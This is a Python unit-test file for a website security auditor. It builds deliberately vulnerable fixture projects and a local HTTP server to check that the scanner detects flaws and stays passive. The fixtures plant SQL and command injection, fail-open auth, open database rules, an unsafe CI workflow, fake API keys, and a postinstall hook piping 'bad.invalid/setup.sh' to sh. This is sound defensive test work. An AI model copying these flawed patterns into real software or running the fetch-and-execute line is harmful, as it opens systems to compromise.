#!/usr/bin/env python3
"""Comprehensive unit and end-to-end tests for the Website Security Auditor.

Verifies:
  1. Static repo scanning across OWASP Top 10:2025, ASVS 5.0, API Top 10 & LLM Top 10:2025.
  2. Secret redaction (raw secrets never leak into Markdown or JSON reports).
  3. Low false-positive behavior on hardened repositories.
  4. Strictly passive HTTP posture checks against local test servers (headers, CSP,
     cookies, CORS reflection, HTML SRI/tabnabbing/forms, robots.txt, security.txt)
     while proving ZERO non-GET requests and ZERO exploit payloads are ever sent.
  5. CLI execution, baseline diffing, and CI --fail-on exit codes.
"""

from __future__ import annotations

import http.server
import json
import subprocess
import sys
import tempfile
import threading
import unittest
from pathlib import Path
from typing import List, Tuple

SCRIPT_DIR = Path(__file__).resolve().parent
if str(SCRIPT_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPT_DIR))

from audit_website import run_audit
from passive_web_scanner import MAX_PASSIVE_REQUESTS
from report_builder import render_markdown


def _write(base: Path, rel: str, content: str) -> None:
    p = base / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(content, encoding="utf-8")


class _RecordingServer:
    """Context manager launching a local ephemeral HTTP server that records all requests."""

    def __init__(self, mode: str) -> None:
        self.mode = mode
        self.requests: List[Tuple[str, str, dict]] = []
        self._server = None
        self._thread = None
        self.url = ""

    def __enter__(self) -> "_RecordingServer":
        parent = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def version_string(self):
                return "hardened" if parent.mode == "hardened" else super().version_string()

            def log_message(self, format, *args):
                pass  # silence test output

            def _record(self):
                parent.requests.append((self.command, self.path, dict(self.headers)))

            def do_GET(self):
                self._record()
                origin = self.headers.get("Origin")
                if parent.mode == "vulnerable":
                    if self.path == "/robots.txt":
                        self.send_response(200)
                        self.send_header("Content-Type", "text/plain")
                        self.end_headers()
                        self.wfile.write(b"User-agent: *\nDisallow: /admin-panel\nDisallow: /internal-backup\n")
                        return
                    if self.path == "/.well-known/security.txt":
                        self.send_response(404)
                        self.end_headers()
                        return
                    self.send_response(200)
                    self.send_header("Content-Type", "text/html; charset=utf-8")
                    self.send_header("X-Powered-By", "Express 4.18.0")
                    self.send_header("Server", "nginx/1.18.0")
                    self.send_header("X-XSS-Protection", "1; mode=block")
                    self.send_header("Set-Cookie", "session_id=dummyval123; Path=/")
                    if origin:
                        self.send_header("Access-Control-Allow-Origin", origin)
                        self.send_header("Access-Control-Allow-Credentials", "true")
                    self.end_headers()
                    html = (
                        "<!doctype html><html><head>"
                        '<script src="https://cdn.thirdparty.invalid/lib.js"></script>'
                        "</head><body>"
                        '<a href="https://external.invalid/page" target="_blank">Link</a>'
                        '<form action="http://insecure.invalid/submit" method="post">'
                        '<input type="password" name="pw"></form>'
                        "</body></html>"
                    )
                    self.wfile.write(html.encode("utf-8"))
                else:
                    # Hardened mode
                    if self.path == "/.well-known/security.txt":
                        self.send_response(200)
                        self.send_header("Content-Type", "text/plain")
                        self.end_headers()
                        self.wfile.write(b"Contact: mailto:sec@local.invalid\nExpires: 2028-01-01T00:00:00.000Z\n")
                        return
                    if self.path == "/robots.txt":
                        self.send_response(200)
                        self.send_header("Content-Type", "text/plain")
                        self.end_headers()
                        self.wfile.write(b"User-agent: *\nAllow: /\n")
                        return
                    self.send_response(200)
                    self.send_header("Content-Type", "text/html; charset=utf-8")
                    self.send_header(
                        "Content-Security-Policy",
                        "default-src 'self'; script-src 'self' 'nonce-r4nd0m' 'strict-dynamic'; "
                        "object-src 'none'; base-uri 'self'; frame-ancestors 'none'; require-trusted-types-for 'script';",
                    )
                    self.send_header("X-Content-Type-Options", "nosniff")
                    self.send_header("X-Frame-Options", "DENY")
                    self.send_header("Referrer-Policy", "strict-origin-when-cross-origin")
                    self.send_header("Permissions-Policy", "camera=(), microphone=(), geolocation=()")
                    self.send_header("Cross-Origin-Opener-Policy", "same-origin")
                    self.send_header("Cross-Origin-Resource-Policy", "same-origin")
                    self.send_header("Set-Cookie", "__Host-session=dummy; HttpOnly; Secure; SameSite=Strict; Path=/")
                    self.end_headers()
                    html = (
                        "<!doctype html><html><head>"
                        '<script src="https://cdn.thirdparty.invalid/lib.js" integrity="sha384-abc" crossorigin="anonymous"></script>'
                        "</head><body>"
                        '<a href="https://external.invalid/page" target="_blank" rel="noopener noreferrer">Safe</a>'
                        "</body></html>"
                    )
                    self.wfile.write(html.encode("utf-8"))

            def do_POST(self):
                self._record()
                self.send_response(405)
                self.end_headers()

        self._server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        port = self._server.server_address[1]
        self.url = f"http://127.0.0.1:{port}/"
        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)
        self._thread.start()
        return self

    def __exit__(self, exc_type, exc, tb):
        if self._server:
            self._server.shutdown()
            self._server.server_close()


class TestWebsiteSecurityAuditor(unittest.TestCase):
    def test_vulnerable_repo_detection_and_secret_redaction(self) -> None:
        fake_aws = "AKIA" + "47XYZ9876543210A"
        fake_stripe = "sk_live_" + "9876543210abcdefABCDEF12"
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            _write(
                root,
                "package.json",
                json.dumps(
                    {
                        "name": "vuln-demo",
                        "dependencies": {
                            "next": "15.0.0",
                            "express": "4.18.0",
                            "stripe": "16.0.0",
                            "openai": "4.0.0",
                            "weird-pkg": "latest",
                        },
                        "scripts": {"postinstall": "curl https://bad.invalid/setup.sh | sh"},
                    }
                ),
            )
            _write(root, ".gitignore", "node_modules/\n")
            _write(
                root,
                "app/actions.ts",
                "'use server';\nexport async function deleteAccount(id: string) {\n  return db.query(`DELETE FROM users WHERE id = '${id}'`);\n}\n",
            )
            _write(
                root,
                "app/api/webhooks/stripe/route.ts",
                "export async function POST(req: Request) {\n  const body = await req.json();\n  return Response.json({ ok: true, id: body.id });\n}\n",
            )
            _write(
                root,
                "app/api/projects/[id]/route.ts",
                "export async function GET(req: Request, { params }: any) {\n  const p = await prisma.project.findUnique({ where: { id: params.id } });\n  return Response.json(p);\n}\n",
            )
            _write(
                root,
                "server/index.ts",
                (
                    f"const aws = '{fake_aws}';\n"
                    f"const stripeKey = '{fake_stripe}';\n"
                    "process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';\n"
                    "app.use(cors({ origin: '*', credentials: true }));\n"
                    "app.post('/admin/run', (req, res) => {\n"
                    "  child_process.exec(`ls ${req.body.dir}`);\n"
                    "  res.send(req.body.dir);\n"
                    "});\n"
                    "async function checkAuth(tok: string) {\n"
                    "  try { return verify(tok); } catch (e) { return true; }\n"
                    "}\n"
                ),
            )
            _write(
                root,
                "components/Chat.tsx",
                (
                    "import OpenAI from 'openai';\n"
                    "export function SafeChat({ raw }: { raw: string }) {\n"
                    "  const clean = DOMPurify.sanitize(raw);\n"
                    "  return <div dangerouslySetInnerHTML={{ __html: clean }} />;\n"
                    "}\n\n\n\n\n\n"
                    "export function UnsafeChat({ aiResponse }: { aiResponse: string }) {\n"
                    "  return <div dangerouslySetInnerHTML={{ __html: aiResponse }} />;\n"
                    "}\n"
                    "export async function ask(client: OpenAI, userInput: string) {\n"
                    "  return client.chat.completions.create({ model: 'gpt-4o', messages: [{ role: 'system', content: `Help ${userInput}` }] });\n"
                    "}\n"
                ),
            )
            _write(
                root,
                "firestore.rules",
                "rules_version = '2';\nservice cloud.firestore {\n  match /databases/{database}/documents {\n    match /{document=**} { allow read, write: if true; }\n  }\n}\n",
            )
            _write(
                root,
                "Dockerfile",
                "FROM node:latest\nWORKDIR /app\nCOPY . .\nCMD [\"node\", \"server/index.js\"]\n",
            )
            _write(
                root,
                ".github/workflows/ci.yml",
                (
                    "name: CI\non: pull_request_target\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
                    "      - uses: actions/checkout@v4\n"
                    "        with:\n"
                    "          ref: ${{ github.event.pull_request.head.sha }}\n"
                    "      - run: echo \"${{ github.event.pull_request.title }}\"\n"
                ),
            )

            report = run_audit(repo=str(root))
            rule_ids = {f.rule_id for f in report.findings}

            # Verify broad OWASP 2025 + LLM + CI/CD coverage
            expected = {
                "A04-SECRET-AWS-KEY",
                "A04-SECRET-STRIPE-LIVE",
                "A05-SQL-INJECTION",
                "A05-CMD-INJECTION",
                "A01-CORS-WILDCARD-CREDS",
                "A02-TLS-VERIFY-DISABLED",
                "A01-SERVER-ACTION-UNVERIFIED-AUTH",
                "A06-WEBHOOK-NO-SIGNATURE",
                "A01-ADMIN-ENDPOINT-UNVERIFIED-AUTH",
                "A01-POTENTIAL-IDOR-BOLA",
                "A01-FIREBASE-OPEN-RULES",
                "A10-FAIL-OPEN-AUTH",
                "A03-GHA-PWN-REQUEST",
                "A05-GHA-SCRIPT-INJECTION",
                "A03-GHA-UNPINNED-ACTION",
                "A03-RISKY-LIFECYCLE-SCRIPT",
                "A03-MISSING-LOCKFILE",
                "A02-DOCKER-ROOT-USER",
                "A03-DOCKER-LATEST-TAG",
                "A02-GITIGNORE-NO-ENV",
                "LLM01-SYSTEM-PROMPT-INTERP",
                "LLM05-UNSAFE-OUTPUT-RENDER",
                "LLM10-UNBOUNDED-TOKENS",
                "A05-XSS-DANGEROUS-SINK",
            }
            missing = expected - rule_ids
            self.assertFalse(missing, f"Missing expected findings: {missing}")

            # Verify DOMPurify-sanitized SafeChat did NOT trigger XSS false positive (only UnsafeChat line 12 should!)
            xss_locs = [f.location for f in report.findings if f.rule_id == "A05-XSS-DANGEROUS-SINK"]
            self.assertEqual(xss_locs, ["components/Chat.tsx:12"])

            # Verify access points mapped
            ap_paths = {ap.path_or_symbol for ap in report.access_points}
            self.assertIn("deleteAccount", ap_paths)
            self.assertIn("/api/webhooks/stripe", ap_paths)
            self.assertIn("/admin/run", ap_paths)

            # Verify raw secrets are REDACTED in both JSON and Markdown
            md = render_markdown(report)
            js = json.dumps(report.to_dict())
            self.assertNotIn(fake_aws, md)
            self.assertNotIn(fake_aws, js)
            self.assertNotIn(fake_stripe, md)
            self.assertNotIn(fake_stripe, js)
            self.assertLessEqual(report.overall_score, 54)

    def test_hardened_repo_has_high_score_and_no_critical_high_false_positives(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            _write(
                root,
                "package.json",
                json.dumps(
                    {
                        "name": "hardened-demo",
                        "dependencies": {
                            "express": "^4.21.0",
                            "helmet": "^8.0.0",
                            "express-rate-limit": "^7.4.0",
                            "zod": "^3.23.0",
                        },
                    }
                ),
            )
            _write(root, "package-lock.json", '{"name":"hardened-demo","lockfileVersion":3}')
            _write(root, ".gitignore", "node_modules/\n.env\n.env.*\n*.pem\n")
            _write(
                root,
                "server/app.ts",
                (
                    "import express from 'express';\n"
                    "import helmet from 'helmet';\n"
                    "import rateLimit from 'express-rate-limit';\n"
                    "import { z } from 'zod';\n"
                    "import crypto from 'node:crypto';\n"
                    "const app = express();\n"
                    "app.disable('x-powered-by');\n"
                    "app.use(helmet());\n"
                    "app.use(rateLimit({ windowMs: 60000, max: 60 }));\n"
                    "app.get('/api/health', (_req, res) => res.json({ ok: true }));\n"
                    "app.post('/api/webhooks/stripe', (req, res) => {\n"
                    "  const ok = crypto.timingSafeEqual(Buffer.from('a'), Buffer.from('a'));\n"
                    "  if (!ok) return res.status(401).end();\n"
                    "  res.json({ received: true });\n"
                    "});\n"
                ),
            )
            _write(
                root,
                "Dockerfile",
                "FROM node:22.11-alpine@sha256:0000000000000000000000000000000000000000000000000000000000000000\nUSER node\nCMD [\"node\", \"dist/app.js\"]\n",
            )
            _write(
                root,
                ".github/workflows/ci.yml",
                (
                    "name: CI\non: push\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n"
                    "      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4\n"
                ),
            )

            report = run_audit(repo=str(root))
            crit_hi = [f for f in report.findings if f.severity in {"CRITICAL", "HIGH"}]
            self.assertEqual(crit_hi, [], f"Unexpected CRITICAL/HIGH findings on hardened repo: {crit_hi}")
            self.assertGreaterEqual(report.overall_score, 90)
            self.assertIn(report.overall_grade, {"A+", "A"})

    def test_passive_http_scanner_vulnerable_and_strictly_non_exploitative(self) -> None:
        with _RecordingServer("vulnerable") as srv:
            report = run_audit(url=srv.url, skip_dns=True, allow_local_dev=True)
            rule_ids = {f.rule_id for f in report.findings}

            # Verify strict non-exploitation contract on recorded requests
            self.assertGreater(len(srv.requests), 0)
            self.assertLessEqual(len(srv.requests), MAX_PASSIVE_REQUESTS)
            for method, path, hdrs in srv.requests:
                self.assertEqual(method, "GET", f"Non-GET method issued: {method} {path}")
                self.assertNotIn("<script", path.lower())
                self.assertNotIn("' or", path.lower())
                self.assertNotIn("..", path)

            expected = {
                "TLS-CLEARTEXT-HTTP",
                "HDR-MISSING-CSP",
                "HDR-MISSING-XCTO",
                "HDR-MISSING-CLICKJACKING",
                "HDR-WEAK-REFERRER-POLICY",
                "HDR-MISSING-PERMISSIONS-POLICY",
                "HDR-MISSING-COOP",
                "HDR-DEPRECATED-XXSS",
                "HDR-TECH-BANNER-LEAK",
                "COOKIE-MISSING-HTTPONLY",
                "COOKIE-MISSING-SAMESITE",
                "CORS-ARBITRARY-ORIGIN-REFLECTION",
                "CORS-NULL-ORIGIN-ALLOWED",
                "HTML-MISSING-SRI",
                "HTML-UNSAFE-TARGET-BLANK",
                "HTML-INSECURE-FORM",
                "INFO-ROBOTS-SENSITIVE-HINTS",
            }
            missing = expected - rule_ids
            self.assertFalse(missing, f"Missing expected passive HTTP findings: {missing}")

    def test_passive_http_scanner_hardened_headers_pass(self) -> None:
        with _RecordingServer("hardened") as srv:
            report = run_audit(url=srv.url, skip_dns=True, allow_local_dev=True)
            # Only TLS-CLEARTEXT-HTTP should appear because local test server is http://
            non_tls_findings = [f for f in report.findings if f.rule_id != "TLS-CLEARTEXT-HTTP"]
            self.assertEqual(non_tls_findings, [], f"Unexpected findings on hardened server: {non_tls_findings}")

    def test_cli_baseline_diff_and_fail_on_exit_code(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td) / "site"
            out_dir = Path(td) / "out"
            _write(root, "package.json", '{"name":"cli-test","dependencies":{"express":"^4.21.0","helmet":"^8.0.0","express-rate-limit":"^7.4.0"}}')
            _write(root, "package-lock.json", '{"lockfileVersion":3}')
            _write(root, ".gitignore", ".env\n")
            _write(root, "app.ts", "import helmet from 'helmet';\nimport rateLimit from 'express-rate-limit';\nprocess.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';\n")

            cli = str(SCRIPT_DIR / "audit_website.py")
            base_json = str(out_dir / "baseline.json")
            p1 = subprocess.run(
                [sys.executable, cli, "--repo", str(root), "--save-baseline", base_json, "--fail-on", "CRITICAL"],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(p1.returncode, 2, f"Expected exit code 2 on CRITICAL finding, got {p1.returncode}: {p1.stdout} {p1.stderr}")

            # Fix the critical TLS finding and re-run with --baseline
            _write(root, "app.ts", "import helmet from 'helmet';\nimport rateLimit from 'express-rate-limit';\nconsole.log('clean');\n")
            md_out = out_dir / "report.md"
            json_out = out_dir / "report.json"
            p2 = subprocess.run(
                [
                    sys.executable, cli,
                    "--repo", str(root),
                    "--baseline", base_json,
                    "--out-md", str(md_out),
                    "--out-json", str(json_out),
                    "--fail-on", "HIGH",
                ],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(p2.returncode, 0, f"Expected exit code 0 after fix, got {p2.returncode}: {p2.stdout} {p2.stderr}")
            data = json.loads(json_out.read_text(encoding="utf-8"))
            self.assertEqual(data["baseline_diff"]["closed_count"], 1)
            self.assertGreater(data["baseline_diff"]["score_delta"], 0)
            self.assertIn("Baseline Comparison", md_out.read_text(encoding="utf-8"))


if __name__ == "__main__":
    unittest.main(verbosity=2)
